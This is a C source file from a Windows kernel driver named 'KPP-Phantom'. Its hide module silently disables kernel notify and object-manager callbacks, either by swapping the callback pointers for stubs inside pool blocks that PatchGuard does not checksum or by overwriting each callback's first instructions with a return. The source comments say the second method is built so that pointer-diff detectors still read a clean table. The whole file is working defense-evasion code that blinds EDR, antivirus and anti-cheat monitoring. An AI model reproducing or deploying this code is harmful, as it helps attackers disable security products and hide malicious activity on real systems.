/*
 * KPP-Phantom - hide.c
 *
 * Callback neutralization in two styles:
 *
 *   1. Pool-level pointer swap (--own / --nt)
 *      PatchGuard checksums the static notify routine arrays in ntoskrnl .data
 *      and PsLoadedModuleList. It does not checksum the NonPagedPoolNx blocks
 *      those arrays reference. This path rewrites only pointers inside those
 *      pool blocks:
 *        EX_CALLBACK_ROUTINE_BLOCK (+0x08 Function)
 *            -> KppStubNotify   (returns STATUS_SUCCESS, ignores all args)
 *        OB operation block (+0x28 PreOperation, +0x30 PostOperation)
 *            -> KppStubObPre    (returns OB_PREOP_SUCCESS = 0)
 *            -> KppStubObPost   (VOID)
 *      A baseline-diff detector (GOTCHA) sees that swap: pointers in the
 *      notify arrays no longer match its snapshot or the registered modules.
 *
 *   2. Ghost mode (--ghost, default)
 *      Never touches a callback pointer or any PatchGuard-watched array or
 *      list. Patches the first instruction(s) of each callback entry itself:
 *        VOID callbacks (Ps notify, OB post) -> C3        (ret)
 *        OB pre-operation                    -> 33 C0 C3  (xor eax,eax; ret)
 *      The registered pointer stays bit-identical, so pointer-diff scanners
 *      read a clean table while the callback body never executes. Original
 *      entry bytes (8-byte head) are recorded for restore/unload. Entry
 *      writes go through a writable MDL mapping of the code page; CR0.WP is
 *      never touched (a hypervisor guest can pin it and #GP on the write).
 *
 * Invariants:
 *   - never write a NULL pointer (dispatcher calls without a NULL check)
 *   - pointer swaps stay inside a pool block; ghost writes stay in kernel
 *     executable image code (never ntoskrnl data sections)
 *   - original is read first, stored, and read-back verified
 *   - every patch is reversible; DriverUnload restores unconditionally
 */
#include <ntddk.h>
#include "kpp_ioctl.h"
#include "callbacks.h"
#include "resolve.h"
#include "hide.h"

C_ASSERT(sizeof(KPP_PATCH_RECORD) == 40);
C_ASSERT(sizeof(KPP_PATCH_RESPONSE) == 8 + (KPP_PATCH_MAX * 40));
C_ASSERT(sizeof(KPP_HIDE_RESPONSE) == 20);
C_ASSERT(sizeof(KPP_RESTORE_ONE_REQUEST) == 8);
C_ASSERT(sizeof(KPP_HIDE_REQUEST) == 8);
C_ASSERT(sizeof(KPP_CALLBACK_TARGET) == 40);

/* Set by KppHideInitialize: real ntoskrnl `xor eax,eax; ret` function, or 0. */
static ULONG_PTR g_NtStub = 0;

/* ------------------------------------------------------------------------- */
/* Replacement stubs                                                         */
/* ------------------------------------------------------------------------- */

/*
 * Ps notify callback slot. All variants (legacy, Ex, Ex2) reach here through
 * the same EX_CALLBACK_ROUTINE_BLOCK->Function pointer. Returning
 * STATUS_SUCCESS is a no-op for the VOID variants and "do not veto" for the
 * Ex variants. No argument is dereferenced.
 */
__declspec(noinline)
static NTSTATUS
KppStubNotify(PVOID A, PVOID B, PVOID C)
{
    UNREFERENCED_PARAMETER(A);
    UNREFERENCED_PARAMETER(B);
    UNREFERENCED_PARAMETER(C);
    return STATUS_SUCCESS;
}

/* OB_PREOP_CALLBACK_STATUS: OB_PREOP_SUCCESS == 0. */
__declspec(noinline)
static ULONG
KppStubObPre(PVOID Context, PVOID Info)
{
    UNREFERENCED_PARAMETER(Context);
    UNREFERENCED_PARAMETER(Info);
    return 0u;
}

__declspec(noinline)
static VOID
KppStubObPost(PVOID Context, PVOID Info)
{
    UNREFERENCED_PARAMETER(Context);
    UNREFERENCED_PARAMETER(Info);
}

static ULONG64
KppReplacementFor(ULONG Kind, ULONG Mode)
{
    /* NT mode: every slot points at the same real ntoskrnl function whose
     * body is `xor eax,eax; ret` — returns STATUS_SUCCESS / OB_PREOP_SUCCESS
     * and ignores every argument. */
    if (Mode == KPP_HIDE_MODE_NT) {
        return (ULONG64)g_NtStub;
    }

    switch (Kind) {
    case KPP_PATCH_KIND_NOTIFY:  return (ULONG64)(ULONG_PTR)&KppStubNotify;
    case KPP_PATCH_KIND_OB_PRE:  return (ULONG64)(ULONG_PTR)&KppStubObPre;
    case KPP_PATCH_KIND_OB_POST: return (ULONG64)(ULONG_PTR)&KppStubObPost;
    default:                     return 0;
    }
}

/* ------------------------------------------------------------------------- */
/* Patch store                                                               */
/* ------------------------------------------------------------------------- */

typedef struct _KPP_PATCH_SLOT {
    volatile ULONG64 *Field;
    ULONG64           Original;
    ULONG64           Replacement;
    ULONG             Kind;
    ULONG             Table;
    ULONG             Slot;
    BOOLEAN           Active;
} KPP_PATCH_SLOT;

static KPP_PATCH_SLOT        g_Patches[KPP_PATCH_MAX];
static ULONG                 g_PatchCount = 0;
static FAST_MUTEX            g_PatchLock;
static BOOLEAN               g_HideReady = FALSE;
static KPP_CALLBACK_TARGET   g_Targets[KPP_TARGET_MAX];

/* ------------------------------------------------------------------------- */
/* Primitive: aligned 8-byte pointer swap inside a verified pool block       */
/* ------------------------------------------------------------------------- */

/*
 * Patchable fields must be aligned 8-byte slots in kernel pool memory.
 * Anything inside the ntoskrnl image (static notify arrays, .data, .text) is
 * refused outright: those are the regions PatchGuard checksums.
 */
static BOOLEAN
KppValidateFieldAddress(volatile ULONG64 *Field)
{
    ULONG_PTR address = (ULONG_PTR)Field;

    if (Field == NULL || (address & 7u) != 0) {
        return FALSE;
    }
    if (!KppIsKernelAddress(address) || KppNtContains(address)) {
        return FALSE;
    }
    if (!MmIsAddressValid((PVOID)address) || !MmIsAddressValid((PVOID)(address + 7))) {
        return FALSE;
    }
    return TRUE;
}

static BOOLEAN
KppReadPointerField(volatile ULONG64 *Field, PULONG64 ValueOut)
{
    if (ValueOut == NULL || !KppValidateFieldAddress(Field)) {
        return FALSE;
    }
    __try {
        *ValueOut = *Field;
        return TRUE;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return FALSE;
    }
}

static BOOLEAN
KppWritePointerField(volatile ULONG64 *Field, ULONG64 Value)
{
    if (!KppValidateFieldAddress(Field)) {
        return FALSE;
    }
    /* x64: an aligned 8-byte store is atomic; no tearing of the pointer. */
    __try {
        *Field = Value;
        return TRUE;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return FALSE;
    }
}

/* ------------------------------------------------------------------------- */
/* Apply / skip / restore one target                                          */
/* ------------------------------------------------------------------------- */

static VOID
KppCountActive(PULONG TotalActive)
{
    ULONG i;
    ULONG active = 0;

    for (i = 0; i < g_PatchCount; i++) {
        if (g_Patches[i].Active) {
            active++;
        }
    }
    *TotalActive = active;
}

static ULONG
KppFindSlotByField(volatile ULONG64 *Field)
{
    ULONG i;

    for (i = 0; i < g_PatchCount; i++) {
        if (g_Patches[i].Field == Field) {
            return i;
        }
    }
    return KPP_PATCH_MAX;
}

/*
 * Applies one pointer swap. Caller holds g_PatchLock.
 * Never fails silently: each outcome increments exactly one counter.
 */
static NTSTATUS
KppApplyOne(ULONG Kind, ULONG Table, ULONG Slot, volatile ULONG64 *Field,
            ULONG64 Replacement, KPP_HIDE_RESPONSE *Totals)
{
    ULONG64 current = 0;
    ULONG64 verify = 0;
    ULONG existing;

    if (Replacement == 0 || Field == NULL) {
        Totals->Failed++;
        return STATUS_INVALID_PARAMETER;
    }
    if (!KppReadPointerField(Field, &current)) {
        Totals->Failed++;
        return STATUS_ACCESS_VIOLATION;
    }

    existing = KppFindSlotByField(Field);
    if (existing < KPP_PATCH_MAX && g_Patches[existing].Active) {
        /* Same replacement: idempotent. Different: mode switch, re-point. */
        if (g_Patches[existing].Replacement == Replacement) {
            Totals->Skipped++;
            return STATUS_SUCCESS;
        }
        if (!KppWritePointerField(Field, Replacement)) {
            Totals->Failed++;
            return STATUS_IO_DEVICE_ERROR;
        }
        if (!KppReadPointerField(Field, &verify) || verify != Replacement) {
            (VOID)KppWritePointerField(Field, g_Patches[existing].Replacement);
            Totals->Failed++;
            return STATUS_IO_DEVICE_ERROR;
        }
        g_Patches[existing].Replacement = Replacement;
        Totals->Patched++;
        return STATUS_SUCCESS;
    }

    /* Already ours from an earlier run of the same mode. */
    if (current == Replacement) {
        Totals->Skipped++;
        return STATUS_SUCCESS;
    }

    /* The field must currently hold a plausible kernel code pointer. */
    if (!KppIsKernelAddress((ULONG_PTR)current) || !KppIsPlausibleCodeAddress((ULONG_PTR)current)) {
        Totals->Failed++;
        return STATUS_INVALID_ADDRESS;
    }

    if (existing == KPP_PATCH_MAX && g_PatchCount >= KPP_PATCH_MAX) {
        Totals->Failed++;
        return STATUS_INSUFFICIENT_RESOURCES;
    }

    /* Narrow the race with a concurrent unregister: re-read right before the
     * store; if the block changed or was recycled, leave it alone. */
    {
        ULONG64 confirm = 0;
        if (!KppReadPointerField(Field, &confirm) || confirm != current) {
            Totals->Skipped++;
            return STATUS_RETRY;
        }
    }

    if (!KppWritePointerField(Field, Replacement)) {
        Totals->Failed++;
        return STATUS_IO_DEVICE_ERROR;
    }

    /* Read-back verification; on mismatch put the original back. */
    if (!KppReadPointerField(Field, &verify) || verify != Replacement) {
        (VOID)KppWritePointerField(Field, current);
        Totals->Failed++;
        return STATUS_IO_DEVICE_ERROR;
    }

    if (existing == KPP_PATCH_MAX) {
        existing = g_PatchCount++;
    }
    g_Patches[existing].Field = Field;
    g_Patches[existing].Original = current;
    g_Patches[existing].Replacement = Replacement;
    g_Patches[existing].Kind = Kind;
    g_Patches[existing].Table = Table;
    g_Patches[existing].Slot = Slot;
    g_Patches[existing].Active = TRUE;

    Totals->Patched++;
    return STATUS_SUCCESS;
}

/* ------------------------------------------------------------------------- */
/* Ghost mode: disarm callback code, leave every callback pointer intact      */
/* ------------------------------------------------------------------------- */

#define KPP_ENTRY_HEAD_BYTES 8u
#define KPP_GHOST_ZERO_BYTES 0xC3C033ULL   /* LE bytes 33 C0 C3: xor eax,eax; ret */

static BOOLEAN
KppPatchIsEntry(ULONG Kind)
{
    return Kind == KPP_PATCH_KIND_ENTRY_VOID || Kind == KPP_PATCH_KIND_ENTRY_ZERO;
}

static BOOLEAN
KppGhostKindFor(ULONG TargetKind, PULONG EntryKind)
{
    if (EntryKind == NULL) {
        return FALSE;
    }
    switch (TargetKind) {
    case KPP_PATCH_KIND_NOTIFY:
    case KPP_PATCH_KIND_OB_POST:
        *EntryKind = KPP_PATCH_KIND_ENTRY_VOID;
        return TRUE;
    case KPP_PATCH_KIND_OB_PRE:
        *EntryKind = KPP_PATCH_KIND_ENTRY_ZERO;
        return TRUE;
    default:
        return FALSE;
    }
}

static ULONG
KppGhostPatchLen(ULONG EntryKind)
{
    return (EntryKind == KPP_PATCH_KIND_ENTRY_ZERO) ? 3u : 1u;
}

/* Patched 8-byte head: VOID -> C3, OB pre-op -> 33 C0 C3, rest unchanged. */
static ULONG64
KppGhostImage(ULONG64 Head, ULONG EntryKind)
{
    if (EntryKind == KPP_PATCH_KIND_ENTRY_ZERO) {
        return (Head & ~0xFFFFFFULL) | KPP_GHOST_ZERO_BYTES;
    }
    return (Head & ~0xFFULL) | 0xC3ULL;
}

static BOOLEAN
KppCodeHead(ULONG_PTR Address, PULONG64 HeadOut)
{
    UCHAR bytes[KPP_ENTRY_HEAD_BYTES];

    if (HeadOut == NULL || !KppSafeReadBytes(Address, bytes, sizeof(bytes))) {
        return FALSE;
    }
    RtlCopyMemory(HeadOut, bytes, sizeof(bytes));
    return TRUE;
}

/* Locks the single page containing the entry for write, falling back to a
 * read lock if the image PTE refuses write access (the alias mapping is
 * writable either way). Returns NULL on failure; the MDL is freed there. */
static PMDL
KppLockCodePage(ULONG_PTR PageBase, ULONG MapLength)
{
    PMDL mdl;

    mdl = IoAllocateMdl((PVOID)PageBase, MapLength, FALSE, FALSE, NULL);
    if (mdl == NULL) {
        return NULL;
    }
    __try {
        MmProbeAndLockPages(mdl, KernelMode, IoWriteAccess);
        return mdl;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        IoFreeMdl(mdl);
    }

    mdl = IoAllocateMdl((PVOID)PageBase, MapLength, FALSE, FALSE, NULL);
    if (mdl == NULL) {
        return NULL;
    }
    __try {
        MmProbeAndLockPages(mdl, KernelMode, IoReadAccess);
        return mdl;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        IoFreeMdl(mdl);
        return NULL;
    }
}

/*
 * Store PatchLen bytes at an executable kernel address through a writable MDL
 * mapping of the containing page. CR0.WP is never touched: on a machine whose
 * hypervisor pins CR0.WP, `mov cr0` with WP cleared raises #GP and bugchecks
 * 0x3B/0xC0000096 from inside the driver. Caller holds g_PatchLock at
 * PASSIVE_LEVEL. 1-byte and aligned 4-byte forms are single stores (the 3-byte
 * zero image preserves the pre-write byte 3 in the same aligned dword), so no
 * other CPU can observe a torn instruction.
 */
static BOOLEAN
KppCodeCommit(ULONG_PTR Address, ULONG64 PreHead, ULONG64 PostHead, ULONG PatchLen)
{
    UCHAR bytes[4];
    ULONG i;
    ULONG_PTR pageBase;
    ULONG pageOffset;
    PMDL mdl;
    PVOID mapped;
    PUCHAR target;
    BOOLEAN wrote = FALSE;

    if (Address == 0 || PatchLen == 0 || PatchLen > sizeof(bytes)) {
        return FALSE;
    }
    if (!KppIsKernelAddress(Address) || !KppIsPlausibleCodeAddress(Address)) {
        return FALSE;
    }

    pageBase = Address & ~(ULONG_PTR)(PAGE_SIZE - 1);
    pageOffset = (ULONG)(Address - pageBase);
    if (pageOffset + PatchLen > PAGE_SIZE) {
        return FALSE;
    }

    for (i = 0; i < PatchLen; i++) {
        bytes[i] = (UCHAR)((PostHead >> (8u * i)) & 0xFFULL);
    }

    mdl = KppLockCodePage(pageBase, pageOffset + PatchLen);
    if (mdl == NULL) {
        return FALSE;
    }
    mapped = MmMapLockedPagesSpecifyCache(mdl, KernelMode, MmNonCached, NULL, FALSE,
                                          NormalPagePriority | MdlMappingNoExecute);
    if (mapped == NULL) {
        MmUnlockPages(mdl);
        IoFreeMdl(mdl);
        return FALSE;
    }

    target = (PUCHAR)mapped + pageOffset;
    __try {
        if (PatchLen == 1) {
            *target = bytes[0];
        } else if (PatchLen == 3 && (((ULONG_PTR)target & 3u) == 0)) {
            ULONG dword = (ULONG)(PreHead & 0xFF000000ULL);
            dword |= (ULONG)bytes[0] | ((ULONG)bytes[1] << 8) | ((ULONG)bytes[2] << 16);
            *(volatile ULONG *)target = dword;
        } else {
            for (i = 0; i < PatchLen; i++) {
                target[i] = bytes[i];
            }
        }
        wrote = TRUE;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        wrote = FALSE;
    }

    MmUnmapLockedPages(mapped, mdl);
    MmUnlockPages(mdl);
    IoFreeMdl(mdl);
    return wrote;
}

/*
 * When a slot still carries one of our pointer swaps, the real callback entry
 * is the recorded original, not whatever stub the block field now holds.
 */
static ULONG64
KppEffectiveFunction(ULONG_PTR FunctionField, ULONG64 Current)
{
    ULONG i;

    for (i = 0; i < g_PatchCount; i++) {
        if (g_Patches[i].Field == (volatile ULONG64 *)FunctionField &&
            g_Patches[i].Active &&
            !KppPatchIsEntry(g_Patches[i].Kind)) {
            return g_Patches[i].Original;
        }
    }
    return Current;
}

/*
 * Patches one callback entry. Caller holds g_PatchLock. Every outcome
 * increments exactly one counter (Patched / Skipped / Failed).
 */
static NTSTATUS
KppGhostApplyOne(ULONG TargetKind, ULONG Table, ULONG Slot, ULONG_PTR Function,
                 KPP_HIDE_RESPONSE *Totals)
{
    ULONG entryKind = 0;
    ULONG patchLen;
    ULONG64 head = 0;
    ULONG64 image;
    ULONG existing;

    if (Totals == NULL || Function == 0) {
        return STATUS_INVALID_PARAMETER;
    }
    if (!KppGhostKindFor(TargetKind, &entryKind)) {
        Totals->Failed++;
        return STATUS_INVALID_PARAMETER;
    }
    if (!KppIsKernelAddress(Function) || !KppIsPlausibleCodeAddress(Function)) {
        Totals->Failed++;
        return STATUS_INVALID_ADDRESS;
    }
    if (!KppCodeHead(Function, &head)) {
        Totals->Failed++;
        return STATUS_ACCESS_VIOLATION;
    }
    patchLen = KppGhostPatchLen(entryKind);
    image = KppGhostImage(head, entryKind);
    existing = KppFindSlotByField((volatile ULONG64 *)Function);

    if (existing < KPP_PATCH_MAX) {
        KPP_PATCH_SLOT *old = &g_Patches[existing];

        if (old->Active) {
            if (old->Replacement == image) {
                Totals->Skipped++;
                return STATUS_SUCCESS;
            }
            if (old->Kind == KPP_PATCH_KIND_ENTRY_ZERO && entryKind == KPP_PATCH_KIND_ENTRY_VOID) {
                /* A zero-return entry already neutralizes a VOID callback. */
                Totals->Skipped++;
                return STATUS_SUCCESS;
            }
            if (old->Kind == KPP_PATCH_KIND_ENTRY_VOID && entryKind == KPP_PATCH_KIND_ENTRY_ZERO) {
                /* Same entry registered as void and pre-op: upgrade to the
                 * stronger zero-return image so the pre-op returns 0. */
                ULONG64 upgraded;
                if (head != old->Replacement) {
                    Totals->Failed++;
                    return STATUS_RETRY;
                }
                upgraded = KppGhostImage(head, entryKind);
                if (!KppCodeCommit(Function, head, upgraded, patchLen) ||
                    !KppCodeHead(Function, &head) || head != upgraded) {
                    (VOID)KppCodeCommit(Function, upgraded, old->Replacement, patchLen);
                    Totals->Failed++;
                    return STATUS_IO_DEVICE_ERROR;
                }
                old->Replacement = upgraded;
                old->Kind = entryKind;
                Totals->Patched++;
                return STATUS_SUCCESS;
            }
            Totals->Failed++;
            return STATUS_INVALID_PARAMETER;
        }
    }

    /* Entry is already a natural no-op: nothing to write, nothing to record. */
    if (entryKind == KPP_PATCH_KIND_ENTRY_ZERO) {
        if ((head & 0xFFFFFFULL) == KPP_GHOST_ZERO_BYTES) {
            Totals->Skipped++;
            return STATUS_SUCCESS;
        }
    } else if ((head & 0xFFULL) == 0xC3ULL) {
        Totals->Skipped++;
        return STATUS_SUCCESS;
    }

    if (existing == KPP_PATCH_MAX && g_PatchCount >= KPP_PATCH_MAX) {
        Totals->Failed++;
        return STATUS_INSUFFICIENT_RESOURCES;
    }

    if (!KppCodeCommit(Function, head, image, patchLen)) {
        Totals->Failed++;
        return STATUS_IO_DEVICE_ERROR;
    }
    {
        ULONG64 verify = 0;
        if (!KppCodeHead(Function, &verify) || verify != image) {
            (VOID)KppCodeCommit(Function, image, head, patchLen);
            Totals->Failed++;
            return STATUS_IO_DEVICE_ERROR;
        }
    }

    if (existing == KPP_PATCH_MAX) {
        existing = g_PatchCount++;
    }
    g_Patches[existing].Field = (volatile ULONG64 *)Function;
    g_Patches[existing].Original = head;
    g_Patches[existing].Replacement = image;
    g_Patches[existing].Kind = entryKind;
    g_Patches[existing].Table = Table;
    g_Patches[existing].Slot = Slot;
    g_Patches[existing].Active = TRUE;
    Totals->Patched++;
    return STATUS_SUCCESS;
}

/* Validates an optional HIDE request and resolves the effective mode. */
static NTSTATUS
KppResolveHideMode(const KPP_HIDE_REQUEST *Request, PULONG ModeOut)
{
    ULONG mode = KPP_HIDE_MODE_GHOST;

    if (ModeOut == NULL) {
        return STATUS_INVALID_PARAMETER;
    }
    if (Request != NULL) {
        mode = Request->Mode;
    }
    if (mode != KPP_HIDE_MODE_OWN && mode != KPP_HIDE_MODE_NT && mode != KPP_HIDE_MODE_GHOST) {
        return STATUS_INVALID_PARAMETER;
    }
    if (mode == KPP_HIDE_MODE_NT && g_NtStub == 0) {
        return STATUS_NOT_FOUND;
    }
    *ModeOut = mode;
    return STATUS_SUCCESS;
}

/* ------------------------------------------------------------------------- */
/* Public operations                                                         */
/* ------------------------------------------------------------------------- */

NTSTATUS
KppHideInitialize(VOID)
{
    KppStubNotify(NULL, NULL, NULL);
    KppStubObPre(NULL, NULL);
    KppStubObPost(NULL, NULL);

    if (KppReplacementFor(KPP_PATCH_KIND_NOTIFY, KPP_HIDE_MODE_OWN) == 0 ||
        KppReplacementFor(KPP_PATCH_KIND_OB_PRE, KPP_HIDE_MODE_OWN) == 0 ||
        KppReplacementFor(KPP_PATCH_KIND_OB_POST, KPP_HIDE_MODE_OWN) == 0) {
        return STATUS_NOT_FOUND;
    }

    /* Locate a real ntoskrnl function whose body is `xor eax,eax; ret`.
     * Optional: HIDE in NT mode returns STATUS_NOT_FOUND without it. */
    g_NtStub = 0;
    if (KppFindNtZeroRetStub(&g_NtStub)) {
        DbgPrint("KppPhantom: nt zero-ret stub %p\n", (PVOID)g_NtStub);
    } else {
        DbgPrint("KppPhantom: no nt zero-ret stub found; NT mode unavailable\n");
    }

    RtlZeroMemory(g_Patches, sizeof(g_Patches));
    ExInitializeFastMutex(&g_PatchLock);
    g_PatchCount = 0;
    g_HideReady = TRUE;

    DbgPrint("KppPhantom: hide engine ready (notify stub=%p obpre=%p obpost=%p)\n",
             &KppStubNotify, &KppStubObPre, &KppStubObPost);
    return STATUS_SUCCESS;
}

NTSTATUS
KppHideNotify(const KPP_HIDE_REQUEST *Request, KPP_HIDE_RESPONSE *Response)
{
    ULONG count;
    ULONG i;
    ULONG mode = KPP_HIDE_MODE_GHOST;
    NTSTATUS status;

    if (Response == NULL) {
        return STATUS_INVALID_PARAMETER;
    }
    RtlZeroMemory(Response, sizeof(*Response));
    if (!g_HideReady) {
        return STATUS_UNSUCCESSFUL;
    }
    status = KppResolveHideMode(Request, &mode);
    if (!NT_SUCCESS(status)) {
        return status;
    }

    ExAcquireFastMutex(&g_PatchLock);

    count = KppCollectNotifyTargets(g_Targets, KPP_TARGET_MAX);
    if (count == 0) {
        DbgPrint("KppPhantom: hide notify - no targets collected\n");
    }

    for (i = 0; i < count; i++) {
        if (mode == KPP_HIDE_MODE_GHOST) {
            ULONG64 current = 0;
            ULONG64 function;

            if (!KppSafeReadU64(g_Targets[i].FunctionField, &current) || current == 0) {
                Response->Failed++;
                continue;
            }
            function = KppEffectiveFunction(g_Targets[i].FunctionField, current);
            (VOID)KppGhostApplyOne(g_Targets[i].Kind,
                                   g_Targets[i].Table,
                                   g_Targets[i].Slot,
                                   (ULONG_PTR)function,
                                   Response);
        } else {
            volatile ULONG64 *field = (volatile ULONG64 *)g_Targets[i].FunctionField;
            (VOID)KppApplyOne(KPP_PATCH_KIND_NOTIFY,
                              g_Targets[i].Table,
                              g_Targets[i].Slot,
                              field,
                              KppReplacementFor(KPP_PATCH_KIND_NOTIFY, mode),
                              Response);
        }
    }

    Response->Mode = mode;
    KppCountActive(&Response->TotalActive);
    ExReleaseFastMutex(&g_PatchLock);

    DbgPrint("KppPhantom: hide notify mode=%lu patched=%lu skipped=%lu failed=%lu active=%lu\n",
             mode, Response->Patched, Response->Skipped, Response->Failed, Response->TotalActive);

    /* Per-entry failures are reported in the counters; the call itself worked. */
    return STATUS_SUCCESS;
}

NTSTATUS
KppHideOb(const KPP_HIDE_REQUEST *Request, KPP_HIDE_RESPONSE *Response)
{
    ULONG count;
    ULONG i;
    ULONG mode = KPP_HIDE_MODE_GHOST;
    NTSTATUS status;

    if (Response == NULL) {
        return STATUS_INVALID_PARAMETER;
    }
    RtlZeroMemory(Response, sizeof(*Response));
    if (!g_HideReady) {
        return STATUS_UNSUCCESSFUL;
    }
    status = KppResolveHideMode(Request, &mode);
    if (!NT_SUCCESS(status)) {
        return status;
    }

    ExAcquireFastMutex(&g_PatchLock);

    count = KppCollectObTargets(g_Targets, KPP_TARGET_MAX);
    if (count == 0) {
        DbgPrint("KppPhantom: hide ob - no targets collected\n");
    }

    for (i = 0; i < count; i++) {
        if (mode == KPP_HIDE_MODE_GHOST) {
            ULONG64 current = 0;
            ULONG64 function;

            if (!KppSafeReadU64(g_Targets[i].FunctionField, &current) || current == 0) {
                Response->Failed++;
                continue;
            }
            function = KppEffectiveFunction(g_Targets[i].FunctionField, current);
            (VOID)KppGhostApplyOne(g_Targets[i].Kind,
                                   g_Targets[i].Table,
                                   g_Targets[i].Slot,
                                   (ULONG_PTR)function,
                                   Response);
        } else {
            volatile ULONG64 *field = (volatile ULONG64 *)g_Targets[i].FunctionField;
            (VOID)KppApplyOne(g_Targets[i].Kind,
                              g_Targets[i].Table,
                              g_Targets[i].Slot,
                              field,
                              KppReplacementFor(g_Targets[i].Kind, mode),
                              Response);
        }
    }

    Response->Mode = mode;
    KppCountActive(&Response->TotalActive);
    ExReleaseFastMutex(&g_PatchLock);

    DbgPrint("KppPhantom: hide ob mode=%lu patched=%lu skipped=%lu failed=%lu active=%lu\n",
             mode, Response->Patched, Response->Skipped, Response->Failed, Response->TotalActive);

    return STATUS_SUCCESS;
}

NTSTATUS
KppHideStatus(KPP_PATCH_RESPONSE *Response)
{
    ULONG i;

    if (Response == NULL) {
        return STATUS_INVALID_PARAMETER;
    }
    RtlZeroMemory(Response, sizeof(*Response));
    if (!g_HideReady) {
        return STATUS_UNSUCCESSFUL;
    }

    ExAcquireFastMutex(&g_PatchLock);
    Response->Count = g_PatchCount;
    for (i = 0; i < g_PatchCount && i < KPP_PATCH_MAX; i++) {
        KPP_PATCH_RECORD *rec = &Response->Records[i];
        rec->Field = (ULONGLONG)(ULONG_PTR)g_Patches[i].Field;
        rec->Original = g_Patches[i].Original;
        rec->Replacement = g_Patches[i].Replacement;
        rec->Kind = g_Patches[i].Kind;
        rec->Table = g_Patches[i].Table;
        rec->Slot = g_Patches[i].Slot;
        rec->Active = g_Patches[i].Active ? 1u : 0u;
    }
    ExReleaseFastMutex(&g_PatchLock);
    return STATUS_SUCCESS;
}

/* Caller holds g_PatchLock. */
static BOOLEAN
KppRestoreSlot(ULONG Index)
{
    ULONG64 current = 0;

    if (Index >= g_PatchCount || !g_Patches[Index].Active) {
        return FALSE;
    }
    if (KppPatchIsEntry(g_Patches[Index].Kind)) {
        ULONG_PTR entry = (ULONG_PTR)g_Patches[Index].Field;
        ULONG patchLen = KppGhostPatchLen(g_Patches[Index].Kind);

        if (!KppCodeHead(entry, &current)) {
            return FALSE;
        }
        /* Only restore when the entry still holds the image we installed. */
        if (current == g_Patches[Index].Replacement) {
            if (!KppCodeCommit(entry, current, g_Patches[Index].Original, patchLen)) {
                return FALSE;
            }
            if (!KppCodeHead(entry, &current) || current != g_Patches[Index].Original) {
                return FALSE;
            }
        }
        g_Patches[Index].Active = FALSE;
        return TRUE;
    }
    if (!KppReadPointerField(g_Patches[Index].Field, &current)) {
        return FALSE;
    }
    /* Only restore when the field still holds the stub we installed. */
    if (current == g_Patches[Index].Replacement) {
        if (!KppWritePointerField(g_Patches[Index].Field, g_Patches[Index].Original)) {
            return FALSE;
        }
        if (!KppReadPointerField(g_Patches[Index].Field, &current) ||
            current != g_Patches[Index].Original) {
            return FALSE;
        }
    }
    g_Patches[Index].Active = FALSE;
    return TRUE;
}

NTSTATUS
KppHideRestoreAll(KPP_HIDE_RESPONSE *Response)
{
    ULONG i;
    ULONG restored = 0;
    ULONG failed = 0;

    if (Response == NULL) {
        return STATUS_INVALID_PARAMETER;
    }
    RtlZeroMemory(Response, sizeof(*Response));
    if (!g_HideReady) {
        return STATUS_UNSUCCESSFUL;
    }

    ExAcquireFastMutex(&g_PatchLock);
    for (i = 0; i < g_PatchCount; i++) {
        if (!g_Patches[i].Active) {
            continue;
        }
        if (KppRestoreSlot(i)) {
            restored++;
        } else {
            failed++;
        }
    }
    Response->Patched = restored;
    Response->Failed = failed;
    KppCountActive(&Response->TotalActive);
    ExReleaseFastMutex(&g_PatchLock);

    DbgPrint("KppPhantom: restore all restored=%lu failed=%lu active=%lu\n",
             restored, failed, Response->TotalActive);
    return STATUS_SUCCESS;
}

NTSTATUS
KppHideRestoreOne(const KPP_RESTORE_ONE_REQUEST *Request, KPP_HIDE_RESPONSE *Response)
{
    BOOLEAN ok = FALSE;

    if (Request == NULL || Response == NULL) {
        return STATUS_INVALID_PARAMETER;
    }
    RtlZeroMemory(Response, sizeof(*Response));
    if (!g_HideReady) {
        return STATUS_UNSUCCESSFUL;
    }
    if (Request->Index >= g_PatchCount) {
        return STATUS_INVALID_PARAMETER;
    }

    ExAcquireFastMutex(&g_PatchLock);
    if (g_Patches[Request->Index].Active) {
        ok = KppRestoreSlot(Request->Index);
    } else {
        Response->Skipped = 1;
    }
    if (ok) {
        Response->Patched = 1;
    } else if (Response->Skipped == 0) {
        Response->Failed = 1;
    }
    KppCountActive(&Response->TotalActive);
    ExReleaseFastMutex(&g_PatchLock);
    return STATUS_SUCCESS;
}

VOID
KppHideTeardown(VOID)
{
    ULONG i;
    ULONG failed = 0;

    if (!g_HideReady) {
        return;
    }

    ExAcquireFastMutex(&g_PatchLock);
    for (i = 0; i < g_PatchCount; i++) {
        if (!g_Patches[i].Active) {
            continue;
        }
        if (!KppRestoreSlot(i)) {
            failed++;
        }
    }
    g_PatchCount = 0;
    g_HideReady = FALSE;
    ExReleaseFastMutex(&g_PatchLock);

    /* Give any in-flight call through a stub a moment to return before the
     * image is unmapped. DriverUnload runs at PASSIVE_LEVEL. */
    {
        LARGE_INTEGER delay;
        delay.QuadPart = -10000; /* relative 1 ms */
        (VOID)KeDelayExecutionThread(KernelMode, FALSE, &delay);
    }

    if (failed != 0) {
        DbgPrint("KppPhantom: WARNING teardown failed to restore %lu callback pointer(s)\n", failed);
    } else {
        DbgPrint("KppPhantom: teardown restored all callback pointers\n");
    }
}
